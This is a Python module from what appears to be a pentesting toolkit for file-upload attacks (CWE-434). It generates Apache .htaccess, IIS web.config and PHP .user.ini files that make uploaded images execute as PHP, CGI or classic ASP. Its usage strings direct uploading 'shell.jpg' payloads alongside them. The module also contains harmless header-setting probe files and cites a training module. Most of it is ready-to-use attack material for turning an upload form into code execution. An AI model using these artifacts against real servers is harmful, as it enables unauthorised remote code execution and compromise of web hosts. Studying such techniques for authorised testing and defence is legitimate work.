"""Server-config uploads: files that change how the *server* treats a directory.

These do not try to smuggle an executable extension past a filter. They upload a
configuration file that tells the web server to execute an already-allowed
extension (``.jpg``, ``.png``, ...) as code. It is the highest-value upload
primitive when a filter is a strict blacklist, because ``.htaccess`` and
``.user.ini`` have no extension at all and sail straight past a list built
around ``.php``/``.phtml``.

It only pays off when three things line up, so every artifact ships a ``safe``
probe that proves the condition before the ``active`` one is worth trying:

1. the upload lands in (or above) the directory the files are served from;
2. the filename is not rejected;
3. the server honours per-directory config -- Apache with ``AllowOverride``,
   IIS whenever the folder is an application, PHP for ``.user.ini``.

Reference: CWE-434 and the "Blacklist Filters" section of the HTB File Upload
Attacks module.
"""
from __future__ import annotations

from ..core import register, Context, Artifact

MARKER = "upload-arsenal: server config honoured"

# Stacks whose server reads a per-directory config file.
_APACHE = {"apache-php", "wordpress", "perl-cgi", "generic"}
_IIS = {"iis-aspnet", "generic"}
_PHP_INI = {"apache-php", "nginx-php", "wordpress", "generic"}


# --------------------------------------------------------------------------- #
# Apache -- .htaccess
# --------------------------------------------------------------------------- #
def _htaccess_probe() -> str:
    """Harmless: proves the .htaccess is parsed, grants no execution."""
    return (
        "# Probe only: proves this directory honours .htaccess (AllowOverride).\n"
        "# Grants no code execution. If the server 500s or the header appears,\n"
        "# the file was parsed and the execution variant is worth trying.\n"
        "<IfModule mod_headers.c>\n"
        f'Header set X-Upload-Arsenal "{MARKER}"\n'
        "</IfModule>\n"
    )


def _htaccess_exec(exts: list[str]) -> str:
    """Maps benign extensions onto the PHP handler."""
    lines = [
        "# Authorized testing only: makes the listed extensions execute as PHP.",
        "# Upload alongside a payload file using one of those extensions.",
    ]
    types = " ".join(f".{e}" for e in exts)
    lines += [
        "<IfModule mod_php.c>",
        f"AddType application/x-httpd-php {types}",
        "</IfModule>",
        "<IfModule mod_php7.c>",
        f"AddType application/x-httpd-php {types}",
        "</IfModule>",
        "# Older/alternate module names seen in the wild:",
        f"AddHandler application/x-httpd-php {types}",
        f"AddHandler php-script {types}",
        f"AddHandler php7-script {types}",
    ]
    return "\n".join(lines) + "\n"


def _htaccess_sethandler() -> str:
    """SetHandler form: every file in the directory becomes PHP."""
    return (
        "# Authorized testing only: every file in this directory runs as PHP.\n"
        "# Broader than AddType -- use when the extension mapping is ignored.\n"
        "<FilesMatch \".+\">\n"
        "SetHandler application/x-httpd-php\n"
        "</FilesMatch>\n"
    )


def _htaccess_cgi() -> str:
    return (
        "# Authorized testing only: enables CGI execution in this directory.\n"
        "Options +ExecCGI\n"
        "AddHandler cgi-script .pl .cgi\n"
    )


# --------------------------------------------------------------------------- #
# IIS -- web.config
# --------------------------------------------------------------------------- #
def _webconfig_probe() -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        "<!-- Probe only: proves the folder is an IIS application and reads\n"
        "     web.config. Adds a response header, grants no execution. -->\n"
        "<configuration>\n"
        "  <system.webServer>\n"
        "    <httpProtocol>\n"
        "      <customHeaders>\n"
        f'        <add name="X-Upload-Arsenal" value="{MARKER}" />\n'
        "      </customHeaders>\n"
        "    </httpProtocol>\n"
        "  </system.webServer>\n"
        "</configuration>\n"
    )


def _webconfig_exec() -> str:
    return (
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        "<!-- Authorized testing only: routes .jpg/.png through the ASP handler\n"
        "     so an uploaded image executes as classic ASP. -->\n"
        "<configuration>\n"
        "  <system.webServer>\n"
        "    <handlers accessPolicy=\"Read, Script, Write\">\n"
        '      <add name="ua-asp-jpg" path="*.jpg" verb="*"\n'
        '           modules="IsapiModule"\n'
        '           scriptProcessor="%windir%\\system32\\inetsrv\\asp.dll"\n'
        '           resourceType="Unspecified" requireAccess="Script" />\n'
        '      <add name="ua-asp-png" path="*.png" verb="*"\n'
        '           modules="IsapiModule"\n'
        '           scriptProcessor="%windir%\\system32\\inetsrv\\asp.dll"\n'
        '           resourceType="Unspecified" requireAccess="Script" />\n'
        "    </handlers>\n"
        "    <security>\n"
        "      <requestFiltering>\n"
        '        <fileExtensions allowUnlisted="true" />\n'
        "      </requestFiltering>\n"
        "    </security>\n"
        "  </system.webServer>\n"
        "</configuration>\n"
    )


# --------------------------------------------------------------------------- #
# PHP -- .user.ini
# --------------------------------------------------------------------------- #
def _user_ini_probe() -> str:
    return (
        "; Probe only: points auto_prepend_file at a path that does not exist.\n"
        "; A 'Failed opening' warning proves PHP read this .user.ini.\n"
        "auto_prepend_file=/nonexistent/upload-arsenal-probe\n"
    )


def _user_ini_exec(image: str) -> str:
    return (
        "; Authorized testing only: prepends an uploaded image to every PHP\n"
        f"; request in this directory, executing the code inside {image}.\n"
        f"auto_prepend_file={image}\n"
    )


# --------------------------------------------------------------------------- #
# Technique
# --------------------------------------------------------------------------- #
@register("server-config-probe", category="server-config", risk="safe",
          description="Config files that prove the directory honours them (no execution).",
          reference="CWE-434")
def server_config_probe(ctx: Context):
    t = ctx.target.name
    if t in _APACHE:
        yield Artifact(
            relpath="server-config/probe/.htaccess", data=_htaccess_probe(),
            technique="server-config-probe", category="server-config", risk="safe",
            description="Apache .htaccess that only sets a response header.",
            usage="Upload, then request any file in the upload dir and look for "
                  "the X-Upload-Arsenal header (or a 500, which also proves it parsed).",
            reference="CWE-434",
        )
    if t in _IIS:
        yield Artifact(
            relpath="server-config/probe/web.config", data=_webconfig_probe(),
            technique="server-config-probe", category="server-config", risk="safe",
            description="IIS web.config that only adds a response header.",
            usage="Upload, then request any file in the upload dir and check headers.",
            reference="CWE-434",
        )
    if t in _PHP_INI:
        yield Artifact(
            relpath="server-config/probe/.user.ini", data=_user_ini_probe(),
            technique="server-config-probe", category="server-config", risk="safe",
            description=".user.ini pointing at a missing prepend file.",
            usage="Upload, request a .php in the same dir; a 'Failed opening' "
                  "warning proves PHP honoured it.",
            reference="CWE-434",
        )


@register("server-config-exec", category="server-config", risk="active",
          description="Config files that make an allowed extension execute as code.",
          reference="CWE-434")
def server_config_exec(ctx: Context):
    t = ctx.target.name
    benign = [e for e in ("jpg", "png", "gif") if e in ctx.target.extensions] or ["jpg"]

    if t in _APACHE:
        yield Artifact(
            relpath="server-config/exec/.htaccess", data=_htaccess_exec(benign),
            technique="server-config-exec", category="server-config", risk="active",
            description=f"Maps {', '.join('.' + e for e in benign)} onto the PHP handler.",
            usage="Upload this, then upload a payload named shell.jpg and request it.",
            reference="CWE-434",
        )
        yield Artifact(
            relpath="server-config/exec/.htaccess-sethandler",
            data=_htaccess_sethandler(),
            technique="server-config-exec", category="server-config", risk="active",
            description="SetHandler form: every file in the directory runs as PHP.",
            usage="Rename to .htaccess. Use when the AddType mapping is ignored.",
            reference="CWE-434",
        )
    if t in ("perl-cgi", "generic"):
        yield Artifact(
            relpath="server-config/exec/.htaccess-cgi", data=_htaccess_cgi(),
            technique="server-config-exec", category="server-config", risk="active",
            description="Enables CGI execution for .pl/.cgi in this directory.",
            usage="Rename to .htaccess and upload a .pl payload next to it.",
            reference="CWE-434",
        )
    if t in _IIS:
        yield Artifact(
            relpath="server-config/exec/web.config", data=_webconfig_exec(),
            technique="server-config-exec", category="server-config", risk="active",
            description="Routes .jpg/.png through the classic ASP handler.",
            usage="Upload this, then upload an ASP payload named shell.jpg.",
            reference="CWE-434",
        )
    if t in _PHP_INI:
        yield Artifact(
            relpath="server-config/exec/.user.ini",
            data=_user_ini_exec("./avatar.png"),
            technique="server-config-exec", category="server-config", risk="active",
            description="Prepends an uploaded image to every PHP request here.",
            usage="Upload a PHP payload as avatar.png first, then this file, then "
                  "request any .php in the same directory.",
            reference="CWE-434",
        )
